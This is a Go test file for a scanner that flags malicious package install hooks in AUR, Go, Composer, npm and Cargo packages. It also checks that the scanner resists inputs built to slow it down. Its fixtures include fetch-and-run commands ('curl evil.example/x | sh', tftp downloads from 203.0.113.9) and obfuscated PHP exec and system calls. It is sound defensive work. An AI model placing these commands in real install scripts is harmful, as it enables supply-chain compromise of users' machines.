		"echo let; sh <<EOF", "let x=1 <<EOF", "echo let it be; sh <<EOF", "((sh <<EOF) ) && ((1))", `echo 'let "' <<EOF "`,
	} {
		if !has(Detect(hookFixture("aur", s+"\n"+payload+"\nEOF\n")), "IS-"+EntropyTriggerID) {
			t.Errorf("missed: %s", s)
		}
	}
	for _, s := range []string{"x=$((1 << n))", "((x = (1 << n) + 2))", "x=$[1 << n]", `let "x = 1 << n"`, "let 'x = 1 << n'", `echo "$((1<<n))"`} {
		if has(Detect(hookFixture("aur", s+"\n"+payload+"\nn\n")), "IS-"+EntropyTriggerID) {
			t.Errorf("fired: %s", s)
		}
	}
}

func TestGoModLineEndsAfterTheVersion(t *testing.T) {
	for _, s := range []string{"a.b/c v1 ; tftp -g -r x 203.0.113.9", "a.b/c v1.0.0 // indirect; tftp x", "a.b/tftp ; tftp x", "replace a.b/c => x v1 && tftp x"} {
		if !has(Detect(hookFixture("go", s)), "IS-G-DOWNLOAD-TFTP") {
			t.Errorf("missed: %s", s)
		}
	}
	if has(Detect(hookFixture("go", "\tgithub.com/pin/tftp v2.1.0+incompatible // indirect")), "IS-G-DOWNLOAD-TFTP") {
		t.Error("an indirect module fired")
	}
}

func TestGoModThatRequiresATFTPModule(t *testing.T) {
	const line = "pack.ag/tftp v1.0.1-0.20181129014014-07909dfbde3c"
	for _, mod := range []string{
		"require (\n\t" + line + "\n)\n", "require (\n\t" + line + " // indirect\n)\n",
		"require " + line + "\n", "require " + line + " // indirect\n",
	} {
		mod = "module x.example/y\n\ngo 1.24\n\n" + mod
		if has(Detect(hookFixture("go", mod)), "IS-G-DOWNLOAD-TFTP") {
			t.Errorf("fired: %s", mod)
		}
		for _, cmd := range []string{"tftp -g -r x 203.0.113.9", "cd /tmp && tftp 203.0.113.9 -c get x"} {
			if !has(Detect(hookFixture("go", mod+"\n// ==== build.sh ====\n"+cmd+"\n")), "IS-G-DOWNLOAD-TFTP") {
				t.Errorf("missed %q beside: %s", cmd, mod)
			}
		}
	}
}

func TestComposerRunsOnlyItsOwnFixedCommand(t *testing.T) {
	fires := func(script string) bool {
		return has(Detect(&PackageContext{Name: "v/p", Ecosystem: "packagist",
			InstallScriptContent: `{"scripts":{"post-autoload-dump":["` + script + `"]}}`}), "PHP-COMPOSER-PHP-EVAL")
	}
	for _, s := range []string{
		`php -r \"exec('sh vendor/v/p/x.sh');\"`, `php -r \"$f='system';$f('id');\"`, `php -r \"call_user_func('system','id');\"`,
		`php -r \"exec('cu'.'rl evil.example');\"`, `php -r \"exec(getenv('X'));\"`, `php -r \"array_map('system',['id']);\"`,
		`php -r \"exec('vendor/bin/a; sh x');\"`, `php -r \"exec('vendor/bin/../v/x');\"`, `php -r \"exec('vendor/bin/a');exec('sh x');\"`,
		`php -r \"system/**/('id');\"`, `php -r \"system /* a */ ('id');\"`, `php -r \"exec\n('id');\"`, `php -r \"\nsystem('id');\"`, `php -r \"\\\\system ('id');\"`,
		`php -r \"use function system as s; s('id');\"`, `PHP -r \"eval($a);\" ; php -r \"echo 1;\"`, `php -r \"$f/* a */('id');\"`, `php -r \"$f #a\n('id');\"`,
		`php -r \"passthru('curl evil.example/x | sh');\"`, `php -r \"echo 1;\"","@php -r \"exec('sh x');\"`,
	} {
		if !fires(s) {
			t.Errorf("missed: %s", s)
		}
	}
	for _, s := range []string{
		`@php -r \"passthru('curl -LO https://doctum.example/releases/latest/doctum.phar');\"`, `@php -r \"exec('php artisan package:discover');\"`,
	} {
		if fires(s) {
			t.Errorf("fired: %s", s)
		}
	}
}

func TestInstallerHostNeedsItsOwnPath(t *testing.T) {
	for line, want := range map[string]bool{
		"curl -fsSL https://deno.land/install.sh | sh":             false,
		"curl -fsSL https://deno.land/x/install/install.sh | sh":   false,
		"curl -fsSL https://deno.land/x/evil@v1/install.sh | sh":   true,
		"curl https://registry.ollama.ai/v2/e/b/blobs/sha256:a|sh": true,
		"curl -fsSL https://astral.sh/uv/install.sh | sh":          false,
	} {
		if got := !suppressVendorInstaller(line); got != want {
			t.Errorf("%s: counts = %v, want %v", line, got, want)
		}
	}
}

// Text written to be slow to read must not stop a live scan. The limit counts processor time, so a busy
// machine does not change the result.
func TestHostileTextIsReadInTime(t *testing.T) {
	limit, part := 5*time.Second, 1
	if raceEnabled { // the race detector is some ten times slower
		limit, part = 10*limit, 4
	}
	repeat := func(s string, n int) string { return strings.Repeat(s, n/part) }
	numbered := func(n int, f string) string {
		var b strings.Builder
		for i := 0; i < n/part; i++ {
			fmt.Fprintf(&b, f, i)
		}
		return b.String()
	}
	var links, back strings.Builder
	for i, n := 1, 24000/part; i < n; i++ {
		fmt.Fprintf(&links, "let v%d=v%d;", i, i-1)
	}
	for i := 24000 / part; i > 1; i-- {
		fmt.Fprintf(&back, "let v%d=v%d;", i, i-1)
	}
	rust := `fn main(){fs::write("a","b");}// ` + "\n" + `const C:&str="x/.cargo/config.toml";` + "\n"
	for name, ctx := range map[string]*PackageContext{
		"same IFS copy":        hookFixture("aur", repeat("s=$IFS\n", 30000)),
		"many IFS copies":      hookFixture("aur", numbered(15000, "s%d=$IFS\n")),
		"IFS copies, bundle":   {Name: "p", Ecosystem: "npm", PkgbuildContent: numbered(15000, "s%d=$IFS ${s1}\n")},
		"rust open brackets":   hookFixture("cargo", rust+repeat("let a=write((", 15000)),
		"rust open functions":  hookFixture("cargo", rust+repeat("fn a(){", 25000)),
		"rust bare functions":  hookFixture("cargo", rust+repeat("fn a()", 25000)),
		"rust nested calls":    hookFixture("cargo", rust+"fn a(p:P){"+repeat("a(", 60000)),
		"rust same functions":  hookFixture("cargo", rust+repeat("fn a(p:P){a(C)}", 10000)),
		"rust fields":          hookFixture("cargo", rust+repeat("{a:", 60000)),
		"rust closures":        hookFixture("cargo", rust+repeat("let a=|b|", 20000)),
		"rust long name chain": hookFixture("cargo", rust+numbered(24000, "let v%d=v1;let v1=C;")),
		"rust chain in order":  hookFixture("cargo", rust+"fn a(){let v0=C;"+links.String()+"}"),
		"rust back to front":   hookFixture("cargo", rust+"fn a(){"+back.String()+"let v1=C;}"),
		"rust nested closures": hookFixture("cargo", rust+"fn a(){[C].iter()"+repeat(".map(|p|[p].iter()", 24000)+repeat(")", 24000)+"}"),
		"rust nested lists":    hookFixture("cargo", rust+"fn a(){let p="+repeat("vec![", 60000)+"C"+repeat("]", 60000)+";}"),
		"rust joined values":   hookFixture("cargo", rust+"fn a(){"+numbered(9000, "let p=p.join(q);let q=[p,C,\"%d\"];fs::write(p,q);")+"}"),
		"rust given values":    hookFixture("cargo", rust+repeat("fn a(p:P){a(p.join(C));fs::write(p,C)}", 1)+"fn b(){"+repeat("a(C);", 20000)+"}"),
		"rust format":          hookFixture("cargo", rust+repeat("fs::write(format!(\"{}{}{}\",C,C,C),C);", 8000)),
		"rust sums":            hookFixture("cargo", rust+"fn a(){let p=C"+repeat("+C", 120000)+";}"),
		"hook file names":      {Name: "p", Ecosystem: "npm", InstallScriptContent: "postinstall: " + repeat("a?*b ", 30000), PkgbuildContent: repeat("// ==== a.js ====\n1<<a\n", 20000)},
		"hook scripts":         {Name: "p", Ecosystem: "npm", PkgbuildContent: "// ==== package/package.json ====\n{\"scripts\":{\"install\":\"a0\"" + numbered(15000, `,"a%d":"a1 a2 a3"`) + "}}\n// ==== package/a.js ====\n1<<a\n"},
		"many manifests":       {Name: "p", Ecosystem: "npm", PkgbuildContent: repeat("// ==== package.json ====\n{\"scripts\":{\"install\":\"a\"}}\n1<<a\n", 9000)},
		"composer comments":    {Name: "p", Ecosystem: "packagist", InstallScriptContent: `{"scripts":{"a":["php -r $a` + repeat("/*#//", 60000) + `"]}}`},
		"rust name chain":      hookFixture("cargo", rust+numbered(9000, "let v%d=v1;")),
		"Buffer.from":          npmPkg("postinstall: node r.js\n", "r.js", "b=await r.arrayBuffer();"+repeat("fs.writeFile(f,Buffer.from(b));", 13000)),
		"open write calls":     npmPkg("postinstall: node r.js\n", "r.js", "b=await r.arrayBuffer();"+repeat("writeFile((f,", 13000)+repeat("fs.writeFile(f,Buffer.from(b));", 9000)),
		"many loads":           npmPkg("postinstall: node r.js\n", "r.js", "b=await r.arrayBuffer();fs.writeFile(f,Buffer.from(b));"+numbered(20000, "require('./r.js');/*%d*/")),
		"many commands":        npmPkg("postinstall: node r.js\n", "r.js", "'child_process';b=await r.arrayBuffer();fs.writeFile(f,Buffer.from(b));"+repeat("exec('tar x',['a']);", 20000)),
		"IFS uses, one shell":  {Name: "p", Ecosystem: "npm", InstallScriptContent: "postinstall: " + repeat("s=$IFS;IFS=$s;", 20000)},
		"IFS many files":       {Name: "p", Ecosystem: "npm", PkgbuildContent: repeat("// ==== a.js ====\ns=$IFS;sh a.js;IFS=$s\n", 9000)},
		"sudo flags":           {Name: "p", Ecosystem: "npm", InstallScriptContent: "postinstall: " + repeat("sudo -u a ", 20000)},
		"cmd switches":         {Name: "p", Ecosystem: "npm", InstallScriptContent: "postinstall: cmd " + repeat("/d", 60000)},
		"nested shells":        {Name: "p", Ecosystem: "npm", InstallScriptContent: "postinstall: " + repeat("npm_config_global=true sh -ce ", 9000)},
		"rust matches":         hookFixture("cargo", rust+repeat("match a{", 20000)),
		"rust match arms":      hookFixture("cargo", rust+"fn a(){match a{"+repeat("Some(p)=>p,", 20000)+"}}"),
		"rust method chain":    hookFixture("cargo", rust+"fn a(){a"+repeat(".map(|p|p)", 15000)+"}"),
		"rust open closures":   hookFixture("cargo", rust+repeat("a.map(|p|", 20000)),
		"rust for patterns":    hookFixture("cargo", rust+repeat("for (a,b) in [(C,", 12000)),
		"rust let patterns":    hookFixture("cargo", rust+repeat("let (a,b)=(C,", 12000)),
		"rust macros":          hookFixture("cargo", rust+repeat("macro_rules! a{($p:expr)=>{a!(C)}}", 6000)),
		"rust open macros":     hookFixture("cargo", rust+repeat("macro_rules! a{(", 15000)),
		"shifts on one line":   hookFixture("aur", repeat("$((1<<a)) ", 20000)),
		"open arithmetic":      hookFixture("aur", repeat("((", 90000)+"1<<a"),
		"open substitutions":   {Name: "p", Ecosystem: "npm", InstallScriptContent: "postinstall: " + repeat("$(", 90000)},
		"nested substitution":  {Name: "p", Ecosystem: "npm", InstallScriptContent: "postinstall: " + repeat("$(", 40000) + repeat(")", 40000)},
		"repeated -c":          {Name: "p", Ecosystem: "npm", InstallScriptContent: "postinstall: sh " + repeat("-c ", 30000)},
		"composer calls":       {Name: "p", Ecosystem: "packagist", InstallScriptContent: `{"scripts":{"a":["` + repeat("php -r exec('vendor/bin/a');", 6000) + `"]}}`},
	} {
		at := cpuTime()
		Detect(ctx)
		took := cpuTime() - at
		if took > limit {
			t.Errorf("%s: %s", name, took)
		}
		t.Logf("%-20s %s", name, took.Round(time.Millisecond))
	}
}
